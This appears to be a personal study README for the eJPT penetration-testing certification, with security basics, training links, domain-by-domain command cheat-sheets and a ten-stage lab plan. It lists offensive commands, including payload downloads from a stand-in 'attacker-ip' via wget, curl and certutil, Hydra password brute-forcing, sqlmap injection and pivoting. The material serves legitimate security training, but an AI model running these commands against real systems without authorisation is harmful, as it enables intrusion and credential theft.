# eJPT
This is for my learning path.

## Cybersecurity Basics (Start Here)

1. **CIA Triad**
   - **Confidentiality**: Keep data private.
   - **Integrity**: Keep data accurate and unchanged.
   - **Availability**: Keep systems and data accessible.

2. **Core Security Principles**
   - **Least Privilege**: Give only the access needed.
   - **Defense in Depth**: Use multiple security layers.
   - **Zero Trust**: Always verify users/devices.

3. **Common Threats**
   - Phishing
   - Malware and ransomware
   - Password attacks (brute force, credential stuffing)
   - Web attacks (SQL injection, XSS)

4. **Basic Security Hygiene**
   - Use strong, unique passwords + MFA.
   - Keep systems patched and updated.
   - Back up critical data regularly.
   - Monitor logs and unusual activity.

5. **Networking Fundamentals**
   - Understand IP, DNS, HTTP/HTTPS, and ports.
   - Learn firewall and VPN basics.

6. **Next Learning Steps**
   - Linux and command line basics
   - Web application fundamentals
   - Intro to penetration testing methodology

## Crucial Links for Becoming an Expert in Penetration Testing & Ethical Hacking

- **OWASP Top 10** (web risks every pentester must know): https://owasp.org/www-project-top-ten/
- **OWASP Web Security Testing Guide (WSTG)**: https://owasp.org/www-project-web-security-testing-guide/
- **NIST Cybersecurity Framework (CSF 2.0)**: https://www.nist.gov/cyberframework
- **MITRE ATT&CK** (adversary tactics and techniques): https://attack.mitre.org/
- **PortSwigger Web Security Academy** (hands-on web pentesting labs): https://portswigger.net/web-security
- **Hack The Box Academy** (structured offensive-security training): https://academy.hackthebox.com/
- **TryHackMe Learning Paths** (guided beginner-to-advanced labs): https://tryhackme.com/
- **Kali Linux Tools Documentation**: https://www.kali.org/tools/
- **Nmap Reference Guide**: https://nmap.org/book/man.html
- **Metasploit Unleashed**: https://www.offsec.com/metasploit-unleashed/

## Organized eJPT Course Roadmap (Goal: Expert Penetration Tester & Ethical Hacker)

> Always practice legally: only test systems you own or have written permission to assess.

### 1) Assessment Methodologies (25%) — Start Here: Information Gathering

#### 1.1 Information Gathering (Passive/Active Recon)
- **Definition**: Collecting target intelligence before exploitation.
- **Passive Recon**: No direct interaction with target systems.
  - Commands:
    - `whois example.com`
    - `nslookup example.com`
    - `dig example.com any +short`
- **Active Recon**: Direct interaction with target infrastructure.
  - Commands:
    - `ping -c 4 target-ip`
    - `traceroute target-ip`
    - `whatweb http://target`

#### 1.2 Footprinting & Scanning
- **Definition**: Discovering hosts, open ports, services, and operating systems.
- Commands:
  - `nmap -sn 192.168.1.0/24` (host discovery)
  - `nmap -sS -Pn -p- target-ip` (full TCP SYN scan)
  - `nmap -sV -sC target-ip` (service/version + default scripts)
  - `nmap -O target-ip` (OS detection)

#### 1.3 Vulnerability Assessment
- **Definition**: Identifying weak configurations and known vulnerabilities.
- Commands:
  - `nmap --script vuln target-ip`
  - `nikto -h http://target`
  - `searchsploit <service/version>`

---

### 2) Host & Network Auditing (25%)

#### 2.1 System Enumeration
- **Definition**: Extracting useful system/network details from Linux and Windows.
- Linux commands:
  - `id`
  - `uname -a`
  - `ip a`
  - `ss -tulnp`
- Windows commands:
  - `whoami`
  - `systeminfo`
  - `ipconfig /all`
  - `netstat -ano`

#### 2.2 Local Enumeration
- **Definition**: Finding users, permissions, credentials, shares, and sensitive files.
- Commands:
  - `cat /etc/passwd`
  - `sudo -l`
  - `find / -perm -4000 2>/dev/null`
  - `net user`
  - `net localgroup administrators`

#### 2.3 File Transfers
- **Definition**: Moving tools/payloads between attacker and target.
- Commands:
  - `python3 -m http.server 8000` (attacker host)
  - `wget http://attacker-ip:8000/tool` (Linux target)
  - `curl -O http://attacker-ip:8000/tool`
  - `certutil -urlcache -split -f http://attacker-ip/tool.exe tool.exe` (Windows)

---

### 3) Host & Network Penetration Testing (35%)

#### 3.1 Exploitation & Metasploit
- **Definition**: Gaining access by leveraging known vulnerabilities.
- Commands:
  - `msfconsole`
  - `search <service>`
  - `use exploit/...`
  - `set RHOSTS target-ip`
  - `set LHOST attacker-ip`
  - `run`

#### 3.2 Password Attacks
- **Definition**: Testing password strength and credential exposure.
- Commands:
  - `hydra -l user -P /usr/share/wordlists/rockyou.txt ssh://target-ip`
  - `hydra -L users.txt -P pass.txt ftp://target-ip`
  - `john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`

#### 3.3 Pivoting & Port Forwarding
- **Definition**: Reaching internal systems through a compromised host.
- Commands:
  - `ip route`
  - `ssh -L 8080:internal-ip:80 user@pivot-host`
  - `ssh -D 1080 user@pivot-host`
  - `proxychains nmap -sT internal-ip`
  - Metasploit: `run autoroute -s <internal-subnet>`

---

### 4) Web Application Penetration Testing (15%)

#### 4.1 Web Recon & Fuzzing
- **Definition**: Mapping hidden endpoints and attack surface.
- Commands:
  - `gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt`
  - `feroxbuster -u http://target -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`
  - `ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt`

#### 4.2 Web Vulnerabilities
- **Definition**: Discovering flaws like SQLi, auth bypass, and misconfigurations.
- Commands:
  - `sqlmap -u "http://target/item.php?id=1" --dbs`
  - `wfuzz -c -z file,/usr/share/wordlists/rockyou.txt -d "user=admin&pass=FUZZ" http://target/login`
  - Burp Suite (Proxy + Repeater) for manual validation

---

### Extra Topics to Accelerate Expert-Level Growth
- **Reporting**: Write clear findings with risk, impact, evidence, and remediation.
- **Privilege Escalation**: Study Linux/Windows privesc checklists (LinPEAS/WinPEAS usage).
- **Active Directory Basics**: Users, groups, Kerberos, SMB, common AD attack paths.
- **Scripting**: Bash/Python automation for recon and result parsing.
- **OPSEC**: Reduce noisy scans, avoid detection, and preserve evidence.
- **Blue Team Awareness**: Learn logs/alerts defenders use to detect your techniques.

### Suggested Weekly Structure
- **Day 1-2**: Information gathering + scanning labs
- **Day 3**: Enumeration + local auditing labs
- **Day 4**: Exploitation + password attacks
- **Day 5**: Web fuzzing + web exploitation
- **Day 6**: Reporting practice + remediation notes
- **Day 7**: Review weak areas and repeat labs

## 10-Step Hands-On Practice Guide (Basic to High Level)

> Rule: practice only in legal labs (TryHackMe, Hack The Box, PortSwigger labs, CTF ranges).

### Practice 1 — Linux & Networking Foundations (Beginner)
- **Why this matters**: Every pentest starts with shell and network basics.
- **What to practice**:
  - Linux commands: `pwd`, `ls`, `cd`, `cat`, `grep`, `find`, `chmod`, `curl`, `wget`
  - Networking: IP, subnet, DNS, ports, TCP/UDP
- **Where**:
  - https://tryhackme.com/path/outline/presecurity
  - https://overthewire.org/wargames/bandit/
- **Completion goal**: Comfortable navigating Linux and reading network/service output.

### Practice 2 — Passive Recon
- **Why this matters**: Build target intelligence without touching systems directly.
- **What to practice**:
  - WHOIS, DNS records, subdomain discovery basics, technology fingerprinting
- **Where**:
  - https://tryhackme.com/room/googledorking
  - https://tryhackme.com/room/dnsindetail
- **Completion goal**: Produce a recon note with domain, DNS, and technology stack findings.

### Practice 3 — Active Recon & Nmap Scanning
- **Why this matters**: Identify live hosts, open ports, and services.
- **What to practice**:
  - `nmap -sn`, `nmap -sS -p-`, `nmap -sV -sC`, `nmap -O`
- **Where**:
  - https://tryhackme.com/room/furthernmap
  - https://nmap.org/book/man.html
- **Completion goal**: Build a clear service map of a target lab machine.

### Practice 4 — Enumeration (Linux/Windows)
- **Why this matters**: Enumeration reveals the path to access and privilege escalation.
- **What to practice**:
  - Linux: users, groups, processes, SUID, scheduled tasks
  - Windows: users/groups, services, shares, running processes
- **Where**:
  - https://tryhackme.com/room/linuxprivesc
  - https://tryhackme.com/room/windowsprivescarena
- **Completion goal**: Identify at least 3 potential escalation paths per host.

### Practice 5 — Vulnerability Assessment
- **Why this matters**: Turn service information into actionable weaknesses.
- **What to practice**:
  - `nikto`, `nmap --script vuln`, `searchsploit`
- **Where**:
  - https://owasp.org/www-project-web-security-testing-guide/
  - https://tryhackme.com/room/vulnerabilitycapstone
- **Completion goal**: Match discovered services to likely CVEs/misconfigurations.

### Practice 6 — Web Fuzzing & Content Discovery
- **Why this matters**: Hidden endpoints often expose auth bypass or sensitive data.
- **What to practice**:
  - `gobuster`, `feroxbuster`, `ffuf`
- **Where**:
  - https://tryhackme.com/room/ffuf
  - https://portswigger.net/web-security
- **Completion goal**: Find hidden directories/files and prioritize attack surface.

### Practice 7 — Web Exploitation Fundamentals
- **Why this matters**: Web apps are common real-world pentest targets.
- **What to practice**:
  - SQL injection basics, auth logic flaws, session/cookie testing with Burp
- **Where**:
  - https://portswigger.net/web-security/sql-injection
  - https://owasp.org/www-project-top-ten/
- **Completion goal**: Successfully solve beginner web labs and document exploit steps.

### Practice 8 — Password Attacks & Credential Testing
- **Why this matters**: Weak credentials remain one of the top compromise vectors.
- **What to practice**:
  - Hydra for online attacks, John for offline hash cracking
- **Where**:
  - https://tryhackme.com/room/hydra
  - https://tryhackme.com/room/johntheripper0
- **Completion goal**: Recover test credentials and validate access safely in lab targets.

### Practice 9 — Exploitation Frameworks & Pivoting (Advanced)
- **Why this matters**: Real environments require chaining access across segments.
- **What to practice**:
  - Metasploit module workflow, local port forwarding, SOCKS proxy pivoting
- **Where**:
  - https://www.offsec.com/metasploit-unleashed/
  - https://academy.hackthebox.com/
- **Completion goal**: Compromise one machine and reach an internal-only host through pivoting.

### Practice 10 — Full Mini Pentest + Reporting (High Level)
- **Why this matters**: Expert growth comes from end-to-end execution and communication.
- **What to practice**:
  - Scope review, recon, enumeration, exploitation, post-exploitation notes, remediation
  - Write a professional report (risk, impact, evidence, fix recommendations)
- **Where**:
  - https://tryhackme.com/
  - https://app.hackthebox.com/
  - https://attack.mitre.org/
- **Completion goal**: Deliver a complete pentest report with reproducible evidence.

### How to Use These 10 Practices
- Complete steps in order (1 to 10).
- Don’t move up until you can explain your findings clearly.
- Keep one notebook/report per lab: objective, commands used, output, findings, remediation.
- Re-do failed labs after 1 week to build retention.
